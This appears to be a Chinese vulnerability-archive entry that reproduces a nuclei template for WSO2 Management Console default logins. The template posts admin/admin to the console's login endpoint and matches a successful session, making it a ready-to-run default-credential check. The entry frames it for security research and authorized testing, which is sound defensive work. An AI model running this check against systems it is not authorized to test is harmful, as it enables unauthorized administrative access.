---
title: 'wso2-default-login: WSO2 Management Console Default Login'
cve: ''
severity: 高危
type: ''
vendor: wso2
product: WSO2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wso2/wso2-default-login.yaml
biupoc_url: https://poc.biu.life/ti/bjbenNe2O7VhBBTNLZvHWU7e1ofG3pJ46RHYtxdNhILZrs-q0Fb4hz0Eo85Gk9F5M9EHPV31mU8wfw08AednPfSR7Rk9SwB2qjmR
references:
- https://s4e.io/tools/wso2-management-console-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wso2/wso2-default-login.yaml
- https://stackoverflow.com/questions/13653159/default-wso2-esb-server-login-credentials
- https://apim.docs.wso2.com/en/4.5.0/install-and-setup/setup/security/logins-and-passwords/maintaining-logins-and-passwords/
- https://is.docs.wso2.com/en/5.9.0/setup/maintaining-logins-and-passwords/
- https://medium.com/@kosalasananthana/changing-password-in-wso2-carbon-products-5dd5c808587e
- https://www.yenlo.com/blogs/wso2torial-changing-passwords-in-wso2/
- https://is.docs.wso2.com/en/7.0.0/deploy/security/maintain-logins-and-passwords/
- https://accesschecker.net/en/brand/wso2
- https://apim.docs.wso2.com/en/3.0.0/administer/product-security/logins-and-passwords/maintaining-logins-and-passwords/
---

# wso2-default-login: WSO2 Management Console Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bjbenNe2O7VhBBTNLZvHWU7e1ofG3pJ46RHYtxdNhILZrs-q0Fb4hz0Eo85Gk9F5M9EHPV31mU8wfw08AednPfSR7Rk9SwB2qjmR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WSO2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WSO2 Management Console default admin credentials were discovered.

## PoC

```yaml
id: wso2-default-login

info:
  name: WSO2 Management Console Default Login
  author: cocxanh
  severity: high
  description: WSO2 Management Console default admin credentials were discovered.
  reference:
    - https://docs.wso2.com/display/UES100/Accessing+the+Management+Console
    - https://is.docs.wso2.com/en/5.12.0/learn/multi-attribute-login/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: default-login,wso2,vuln

http:
  - raw:
      - |
        POST /carbon/admin/login_action.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork
    redirects: false
    matchers:
      - type: word
        words:
          - "/carbon/admin/index.jsp?loginStatus=true"
          - "JSESSIONID"
        part: header
        condition: and
# digest: 490a0046304402204fcd5c24b4238b6f86f17d40215c13309cb51febf83ac1604581b5b5c0a3d44102200c368e2c6465303a2cbfa3dbbaa94d19a3846e9a5a913fa40b8101da4e9c179b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wso2-default-login-wso2-management-console-default-login.yaml`](../../pocs/2025/2025_wso2-default-login-wso2-management-console-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wso2/wso2-default-login.yaml
- https://s4e.io/tools/wso2-management-console-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wso2/wso2-default-login.yaml
- https://stackoverflow.com/questions/13653159/default-wso2-esb-server-login-credentials
- https://apim.docs.wso2.com/en/4.5.0/install-and-setup/setup/security/logins-and-passwords/maintaining-logins-and-passwords/
- https://is.docs.wso2.com/en/5.9.0/setup/maintaining-logins-and-passwords/
- https://medium.com/@kosalasananthana/changing-password-in-wso2-carbon-products-5dd5c808587e
- https://www.yenlo.com/blogs/wso2torial-changing-passwords-in-wso2/
- https://is.docs.wso2.com/en/7.0.0/deploy/security/maintain-logins-and-passwords/
- https://accesschecker.net/en/brand/wso2
- https://apim.docs.wso2.com/en/3.0.0/administer/product-security/logins-and-passwords/maintaining-logins-and-passwords/
